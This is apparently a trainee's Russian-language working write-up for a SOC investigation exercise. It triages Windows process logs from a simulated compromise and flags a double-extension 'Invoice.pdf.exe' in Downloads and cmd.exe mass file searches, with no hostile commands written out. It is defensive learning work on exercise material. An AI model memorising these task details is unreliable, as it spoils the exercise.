Тут удобнее - https://colab.research.google.com/drive/1RDR-JDLGh543EEsf-7cjOiusmZmF5_Ta?usp=sharing

Ганшин Ярослав Андреевич

Группа дежурных инженеров SOC 2025
Пробегусь быстро по тексту задания...

Итак, пройдемся по файлам, которые мне даны. processes_running_processes.csv - информация о процессах в определенные моменты времени. win_events_process_audit.csv - цепочка родителей и детей ( в контексте процессов ). win_events_powershell_logs.csv - информация о выполненных в powershell скриптах. network_extra_process_connections.csv - сетевые подключения
Я применял AI-инструменты как часть процесса анализа киберинцидента, а результаты дополнительно проверял и связывал с техническими артефактами.
Теперь, собственно, что отменя хотят?

Как скомпроментировали устройство сотрудника? (название вредоносного файла; как сотрудник мог его получить?);
Какие инструменты использовал злоумышленник? Что пытался сделать?
IP-адрес C&C-сервера злоумышленника; *4. Как злоумышленник обошел Windows Defender? *5. Как злоумышленник обошел AMSI?
Так, мне нужно как-то составить цепочку событий, связать их между собой... Как?

Время...

Идентификаторы процессов... PID — уникальный идентификатор процесса в операционной системе. PPID — идентификатор родительского процесса.

Теперь проанализирую файлы внимательнее...

Нагляднее будет сформировать вопросы, на которые отвечает каждый из файлов с логами ( чтобы легче было их анализировать и связать между собой ).

Что запускалось? processes_running_processes

Кто кого запустил? win_events_process_audit

что происходило в PowerShell? win_events_powershell_logs

C кем взаимодействовали процессы? network_extra_process_connections

Так, теперь надо понять, на чем заострять внимание, т.к. данных много, соотв., определились, где ищем, но вот что ищем?

В целом, начинаем искать все подозрительное....

Странные исполняемые файлы... Странные процессы... обфускации..., Непонятные скрипы...

Злоумышленник явно должен был провести разведку... Соотв., надо бы будет обратить внимание на команды типа systeminfo, whoami и т.д.

Также стоит приглядеться к соединениям от странных процессов на нестандартные внешние порты...

Так, перехожу, непосредственно, к расследованию. Быстрый взгляд по каждому файлу ( сколько строк, есть ли моменты, которые сразу в глаза бросаются ). Зачем? Многие зацепки можно обнаружить даже беглым взглядом,сразу получим то, от чего смоем в дальнейшем отталкиваться... Также, хотел бы проанализировать объем информации в каждом файле, чтобы, в дальнейшем, принять меры ( где требуется ) для автоматизации ряда задач...

Открою файлик processes_running_processes. Так, 400 строк... Теперь про столбцы:

_time - время события, т.е., когда процесс был запущен... ( втроая строчка, первый столбец.2024-02-02T18:10:07.000+0300 ). Так, +0300, т.е.в логе время указано для часового пояса UTC+3.

user - учетная запись, которая запутила процесс ( вторая строчка - SYSTEM, т.е., конкретно в этой строчке - от имени самой операционной системы ).

cmdline - командная строка.Т.е., что апустилось и что должно было делать...

name, parent_name...

pid - как уже писал, это уникальный числовой идентификатор процесса в рамках текущей сессии работы системы ( у меня тут,например, 4824 ).

ppid - аналогично, только для "папы".

path - абсолютный путь к исполняемому файлу процесса ( на втройо строчке - C:\Windows\WinSxS\arm64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.22000.2592_none_827da31afefdabef\TiWorker.exe ).

parent_path - родителя.

md5 - уникальная цифровая хэш исполняемого файла ( у меня тут, например, есть такой : 5a34817882647d262ef514418a0b671b , третья строчка). Хэш однозначно идентифицирует файл. В целом, можно бы еще проверять хеши, например, через virustotal, чтобы, если у нас тут известный троян, мы это узнали ( есть много нюансов, которые , как раз, не делают отсуствие в базе нашего хеша гарантией безопасности файла ).

Так, теперь потрачу определенное время на то, чтобы пройтись более внимательно по строкам логов... Зачем? Как писал, чтобы найти, за что зацепиться, а, далее, написать скрипт, который бы преобразовал файл с логами в более.

Написал код, который анализирует файл с логами запущенных процессов и находит подозрительные активности. Фактически, небольшой скрипт просто ищет типичное нестандартное поведение ( заложил ряд параметров, за каждый из которых лог получает + опред. кол-во баллов "опасности"), для начала буду проверять наиболее "опасные" логи. Также, дополнительно, скрипт считает, сколько раз каждая уникальная командная строка встречалась в логах.

Так, теперь я отсортирую таблицу по 1) Времени 2)Опасности. Уже становится гораздо понятнее.

Начнем с самых опасных процессов:

2024-02-02T18:05:04.000+0300,johndoe,,,10796,,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,"43,00",Двойное расширение файла; Исполняемый файл в папке загрузок/временных файлов; Исполняемый файл вне системных папок,3,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" "
2024-02-02T18:25:14.000+0300,johndoe,,,10796,,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,"43,00",Двойное расширение файла; Исполняемый файл в папке загрузок/временных файлов; Исполняемый файл вне системных папок,3,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" "


2024-02-02T18:25:14.000+0300,johndoe,,,11500,,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,"43,00",Двойное расширение файла; Исполняемый файл в папке загрузок/временных файлов; Исполняемый файл вне системных папок,3,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" "
Что мы тут видим? 1)Двойное расширение, типичный случай, когда злоумышленник пытается обмануть систему, прикидыаясь файлом другого назначения.

Что у нас по времени? 2024-02-02T18:05:04.000+0300 ( переводя на человеческий: 2 февраля 2024 года, 18 часов 00 минут 05 секунд, ряд нюаансов опустим ). 2024-02-02T18:25:14.000+0300 2024-02-02T18:25:14.000+0300

Запомнили, двигаемся дальше...

2024-02-02T18:00:05.000+0300,johndoe,,,5908,,C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe,"16,00",Отсутствует MD5 хеш; Исполняемый файл вне системных папок; Редкий процесс,2,"""C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe"" "

2024-02-02T18:00:05.000+0300,johndoe,,,8112,,C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe,"16,00",Отсутствует MD5 хеш; Исполняемый файл вне системных папок; Редкий процесс,2,"""C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe"" "
Что мы тут видим? Исполняемый файл тгшки, выполнялся буквально несколько раз ( 2), хеша нету... Пока что просто возьмем на заметку...

Время? 2024-02-02T18:00:05.000+0300 2024-02-02T18:00:05.000+0300

18:00:05 , т.е. это у нас произошло раньше, чем Invoice.pdf.exe .

2024-02-02T18:00:05.000+0300,johndoe,,,8940,,C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe,"11,00",Исполняемый файл вне системных папок; Редкий процесс,2,
"""C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe"" /background"

2024-02-02T18:00:05.000+0300,johndoe,,,6864,,C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe,"11,00",Исполняемый файл вне системных папок; Редкий процесс,2,
"""C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe"" /background"

2024-02-02T18:00:05.000+0300,SYSTEM,,,4308,,C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\MsMpEng.exe,"11,00",Исполняемый файл вне системных папок; Редкий процесс,2,"""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\MsMpEng.exe"""

2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,4836,,C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\NisSrv.exe,"11,00",Исполняемый файл вне системных папок; Редкий процесс,2,"""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\NisSrv.exe"""

2024-02-02T18:00:05.000+0300,SYSTEM,,,3456,,C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\MsMpEng.exe,"11,00",Исполняемый файл вне системных папок; Редкий процесс,2,"""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\MsMpEng.exe"""
,,,,,,,,,,

2024-02-02T18:05:04.000+0300,LOCAL SERVICE,,,4836,,C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\NisSrv.exe,"11,00",Исполняемый файл вне системных папок; Редкий процесс,2,"""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23110.3-0\NisSrv.exe"""
В 18:00:05 пользователь johndoe запустил два экземпляра OneDrive и два Telegram.exe, одновременно активировались процессы Защитника Windows. 18:05:04 - Продолжает работать служба сетевой инспекции Защитника Windows.

2024-02-02T18:00:05.000+0300,SYSTEM,,,2720,,MemCompression,"8,00",Отсутствует MD5 хеш; Редкий процесс,0,

2024-02-02T18:00:05.000+0300,SYSTEM,,,2288,,MemCompression,"8,00",Отсутствует MD5 хеш; Редкий процесс,0,
,,,,,,,,,,

2024-02-02T18:10:07.000+0300,johndoe,,,4280,,C:\Windows\System32\cmd.exe,"8,00",Массовый поиск чувствительных файлов,6,Массовый поиск файлов... [сокращено]
,,,,,,,,,,

2024-02-02T18:15:09.000+0300,johndoe,,,4280,,C:\Windows\System32\cmd.exe,"8,00",Массовый поиск чувствительных файлов,6,Массовый поиск файлов... [сокращено]

2024-02-02T18:15:09.000+0300,johndoe,,,8492,,C:\Windows\System32\cmd.exe,"8,00",Массовый поиск чувствительных файлов,6,Массовый поиск файлов... [сокращено]
,,,,,,,,,,

2024-02-02T18:20:11.000+0300,johndoe,,,8492,,C:\Windows\System32\cmd.exe,"8,00",Массовый поиск чувствительных файлов,6,Массовый поиск файлов... [сокращено]

2024-02-02T18:20:11.000+0300,johndoe,,,8496,,C:\Windows\System32\cmd.exe,"8,00",Массовый поиск чувствительных файлов,6,Массовый поиск файлов... [сокращено]
,,,,,,,,,,

2024-02-02T18:25:14.000+0300,johndoe,,,8496,,C:\Windows\System32\cmd.exe,"8,00",Массовый поиск чувствительных файлов,6,Массовый поиск файлов... [сокращено]
18:00:05 - Системные процессы MemCompression (т.е. сжатия памяти) работают под учетной записью SYSTEM.

18:10:07 - Пользователь johndoe запускает командную строку (cmd.exe) и начинает массовый поиск файлов.

18:15:09 - Поиск продолжается, теперь работают две командные строки одновременно.

18:20:11 - Активны два процесса поиска, но с другими ID.

18:25:14 - Остается одна командная строка, поиск.

2024-02-02T18:00:05.000+0300,johndoe,,,12896,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,1,C:\Windows\system32\DllHost.exe /Processid:{7EAD5C10-8B3F-11E6-AE22-56B6B6499611}
2024-02-02T18:00:05.000+0300,SYSTEM,,,5776,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s NgcSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,5528,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s PcaSvc
2024-02-02T18:00:05.000+0300,johndoe,,,10424,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=9616 -childID 15 -isForBrowser... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,11656,,C:\Windows\ImmersiveControlPanel\SystemSettings.exe,"3,00",Редкий процесс,2,"""C:\Windows\ImmersiveControlPanel\SystemSettings.exe"" -ServerName:microsoft.windows.immersivecontrolpanel"
2024-02-02T18:00:05.000+0300,johndoe,,,11664,,C:\Windows\System32\ApplicationFrameHost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\ApplicationFrameHost.exe -Embedding
2024-02-02T18:00:05.000+0300,SYSTEM,,,11916,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s UsoSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,11956,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k wusvcs -p -s WaaSMedicSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,12004,,C:\Windows\UUS\arm64\MoUsoCoreWorker.exe,"3,00",Редкий процесс,2,C:\Windows\uus\ARM64\MoUsoCoreWorker.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,12284,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k netsvcs -p
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,612,,C:\Windows\System32\sppsvc.exe,"3,00",Редкий процесс,2,C:\Windows\system32\sppsvc.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,7652,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s StorSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,7944,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p -s wscsvc
2024-02-02T18:00:05.000+0300,johndoe,,,9360,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=7152 -childID 7 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,3264,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s BthAvctpSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,4568,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s CDPSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,4108,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s DispBrokerDesktopSvc
2024-02-02T18:00:05.000+0300,johndoe,,,9608,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=8608 -childID 10 -isForBrowser... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,7160,,C:\Windows\System32\wbem\WmiApSrv.exe,"3,00",Редкий процесс,2,C:\Windows\system32\wbem\WmiApSrv.exe
2024-02-02T18:00:05.000+0300,johndoe,,,8436,,C:\Windows\System32\SecurityHealthSystray.exe,"3,00",Редкий процесс,2,"""C:\Windows\System32\SecurityHealthSystray.exe"" "
2024-02-02T18:00:05.000+0300,SYSTEM,,,8456,,C:\Windows\System32\SecurityHealthService.exe,"3,00",Редкий процесс,2,C:\Windows\system32\SecurityHealthService.exe
2024-02-02T18:00:05.000+0300,johndoe,,,9492,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=8572 -childID 11 -isForBrowser... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,3184,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=9016 -childID 12 -isForBrowser... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,9904,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=5648 -childID 13 -isForBrowser... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,10472,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=9432 -childID 14 -isForBrowser... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,2784,,C:\Program Files\Parallels\Parallels Tools\Services\coherence.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\Services\coherence.exe"""
2024-02-02T18:00:05.000+0300,johndoe,,,7720,,C:\Windows\CCM\SCNotification.exe,"3,00",Редкий процесс,2,"""C:\Windows\CCM\SCNotification.exe"""
2024-02-02T18:00:05.000+0300,johndoe,,,9324,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=7444 -parentBuildID 2024011816... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,5332,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=4980 -parentBuildID 2024011816... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,10580,,C:\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe"" -ServerName:App.AppXtk181tbxbce2qsex02s8tw7hfxa9xb3t.mca"
2024-02-02T18:00:05.000+0300,johndoe,,,10696,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s NPSMSvc
2024-02-02T18:00:05.000+0300,johndoe,,,10780,,C:\Windows\System32\SystemSettingsBroker.exe,"3,00",Редкий процесс,1,C:\Windows\System32\SystemSettingsBroker.exe -Embedding
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,10840,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s BthAvctpSvc
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,10936,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\system32\svchost.exe -k LocalService -p -s SstpSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,11108,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,1,C:\Windows\System32\svchost.exe -k netsvcs
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,11132,,C:\Windows\System32\audiodg.exe,"3,00",Редкий процесс,1,C:\Windows\system32\AUDIODG.EXE 0x00000000000004D4
2024-02-02T18:00:05.000+0300,johndoe,,,2392,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=8456 -childID 8 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,7968,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=8940 -childID 9 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,7084,,C:\Windows\System32\ctfmon.exe,"3,00",Редкий процесс,2,"""ctfmon.exe"""
2024-02-02T18:00:05.000+0300,johndoe,,,3932,,C:\Program Files\Parallels\Parallels Tools\prl_cc.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\prl_cc.exe"""
2024-02-02T18:00:05.000+0300,SYSTEM,,,7496,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p -s WdiSystemHost
2024-02-02T18:00:05.000+0300,johndoe,,,7520,,C:\Program Files\WindowsApps\MicrosoftWindows.Client.WebExperience_424.1301.40.0_arm64__cw5n1h2txyewy\Dashboard\Widgets.exe,"3,00",Редкий процесс,1,"""C:\Program Files\WindowsApps\MicrosoftWindows.Client.WebExperience_424.1301.40.0_arm64__cw5n1h2txye... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,716,,C:\Windows\CCM\CcmExec.exe,"3,00",Редкий процесс,2,C:\Windows\CCM\CcmExec.exe
2024-02-02T18:00:05.000+0300,SYSTEM,,,1028,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s TokenBroker
2024-02-02T18:00:05.000+0300,johndoe,,,8556,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"""
2024-02-02T18:00:05.000+0300,johndoe,,,8768,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=2208 -parentBuildID 2024011816... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,8948,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=2908 -childID 1 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,8256,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=1092 -childID 2 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,8656,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=5412 -parentBuildID 2024011816... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,9568,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=6096 -childID 3 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,9584,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=6192 -childID 4 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,9600,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=6508 -childID 5 -isForBrowser ... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,4348,,C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHo... [сокращено]"
2024-02-02T18:00:05.000+0300,johndoe,,,2908,,C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\SearchHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\SearchHost.exe"" -ServerName:CortanaUI.AppXstmwaab17q5s3y22tp6apqz7a45vwv65.mca"
2024-02-02T18:00:05.000+0300,SYSTEM,,,6148,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k osprivacy -p -s camsvc
2024-02-02T18:00:05.000+0300,johndoe,,,6244,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k UdkSvcGroup -s UdkUserSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,3128,,C:\Program Files\osquery\osqueryd\osqueryd.exe,"3,00",Редкий процесс,2,"""C:\Program Files\osquery\osqueryd\osqueryd.exe"" --flagfile=""C:\Program Files\osquery\osquery.flags"""
2024-02-02T18:00:05.000+0300,johndoe,,,9492,,C:\Windows\CCM\SCNotification.exe,"3,00",Редкий процесс,2,"""C:\Windows\CCM\SCNotification.exe"""
2024-02-02T18:00:05.000+0300,johndoe,,,6408,,C:\Windows\ImmersiveControlPanel\SystemSettings.exe,"3,00",Редкий процесс,2,"""C:\Windows\ImmersiveControlPanel\SystemSettings.exe"" -ServerName:microsoft.windows.immersivecontrolpanel"
2024-02-02T18:00:05.000+0300,SYSTEM,,,3948,,C:\Program Files\Parallels\Parallels Tools\Services\prl_tools.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\Services\prl_tools.exe"""
2024-02-02T18:00:05.000+0300,SYSTEM,,,3104,,C:\Program Files\Parallels\Parallels Tools\Services\prl_tools_service.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\Services\prl_tools_service.exe"""
2024-02-02T18:00:05.000+0300,johndoe,,,7132,,C:\Program Files\Parallels\Parallels Tools\prl_cc.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Parallels\Parallels Tools\prl_cc.exe"""
2024-02-02T18:00:05.000+0300,johndoe,,,4856,,C:\Program Files\WindowsApps\Microsoft.YourPhone_1.22052.136.0_x64__8wekyb3d8bbwe\YourPhone.exe,"3,00",Редкий процесс,2,"""C:\Program Files\WindowsApps\Microsoft.YourPhone_1.22052.136.0_x64__8wekyb3d8bbwe\YourPhone.exe"" -S... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,3024,,C:\Program Files\osquery\osqueryd\osqueryd.exe,"3,00",Редкий процесс,2,"""C:\Program Files\osquery\osqueryd\osqueryd.exe"" ""--flagfile=C:\Program Files\osquery\osquery.flags"" "
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,6540,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\System32\svchost.exe -k LocalService -p -s LicenseManager
2024-02-02T18:00:05.000+0300,johndoe,,,6780,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\DllHost.exe /Processid:{973D20D7-562D-44B9-B70B-5A0F49CCDF3F}
2024-02-02T18:00:05.000+0300,johndoe,,,6912,,C:\Program Files\WindowsApps\Microsoft.YourPhone_1.22052.136.0_x64__8wekyb3d8bbwe\YourPhone.exe,"3,00",Редкий процесс,2,"""C:\Program Files\WindowsApps\Microsoft.YourPhone_1.22052.136.0_x64__8wekyb3d8bbwe\YourPhone.exe"" -S... [сокращено]"
2024-02-02T18:00:05.000+0300,SYSTEM,,,7076,,C:\Windows\System32\SearchIndexer.exe,"3,00",Редкий процесс,2,C:\Windows\system32\SearchIndexer.exe /Embedding
2024-02-02T18:00:05.000+0300,johndoe,,,5812,,C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\SearchHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\SearchHost.exe"" -ServerName:CortanaUI.AppXstmwaab17q5s3y22tp6apqz7a45vwv65.mca"
2024-02-02T18:00:05.000+0300,johndoe,,,1008,,C:\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SystemApps\ShellExperienceHost_cw5n1h2txyewy\ShellExperienceHost.exe"" -ServerName:App.AppXtk181tbxbce2qsex02s8tw7hfxa9xb3t.mca"
2024-02-02T18:00:05.000+0300,johndoe,,,4500,,C:\Windows\System32\ctfmon.exe,"3,00",Редкий процесс,2,"""ctfmon.exe"""
2024-02-02T18:00:05.000+0300,,,,1264,,C:\Windows\System32\dwm.exe,"3,00",Редкий процесс,2,"""dwm.exe"""
2024-02-02T18:00:05.000+0300,SYSTEM,,,3656,,C:\Program Files\Parallels\Parallels Tools\Services\coherence.exe,"3,00",Редкий процесс,2,coherence.exe agent
2024-02-02T18:00:05.000+0300,SYSTEM,,,3832,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\dllhost.exe /Processid:{02D4B3F1-FD88-11D1-960D-00805FC79235}
2024-02-02T18:00:05.000+0300,SYSTEM,,,3288,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s DeviceAssociationService
2024-02-02T18:00:05.000+0300,SYSTEM,,,1144,,C:\Program Files\osquery\osqueryd\osqueryd.exe,"3,00",Редкий процесс,2,"""C:\Program Files\osquery\osqueryd\osqueryd.exe"" ""--flagfile=C:\Program Files\osquery\osquery.flags"" "
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,3924,,C:\Windows\System32\dasHost.exe,"3,00",Редкий процесс,1,dashost.exe {c5cd295d-2b56-4535-825f0b9dc2671c6f}
2024-02-02T18:00:05.000+0300,NETWORK SERVICE,,,1572,,C:\Windows\System32\msdtc.exe,"3,00",Редкий процесс,2,C:\Windows\System32\msdtc.exe
2024-02-02T18:00:05.000+0300,LOCAL SERVICE,,,1596,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalService -p -s CDPSvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,5340,,C:\Windows\System32\msiexec.exe,"3,00",Редкий процесс,2,C:\Windows\system32\msiexec.exe /V
2024-02-02T18:00:05.000+0300,johndoe,,,5380,,C:\Windows\explorer.exe,"3,00",Редкий процесс,2,C:\Windows\Explorer.EXE
2024-02-02T18:00:05.000+0300,SYSTEM,,,5440,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s PcaSvc
2024-02-02T18:00:05.000+0300,johndoe,,,5660,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k ClipboardSvcGroup -p -s cbdhsvc
2024-02-02T18:00:05.000+0300,SYSTEM,,,5716,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s Appinfo
2024-02-02T18:00:05.000+0300,johndoe,,,4340,,C:\Windows\System32\taskhostw.exe,"3,00",Редкий процесс,2,taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}
2024-02-02T18:00:05.000+0300,SYSTEM,,,3048,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -p -s dot3svc
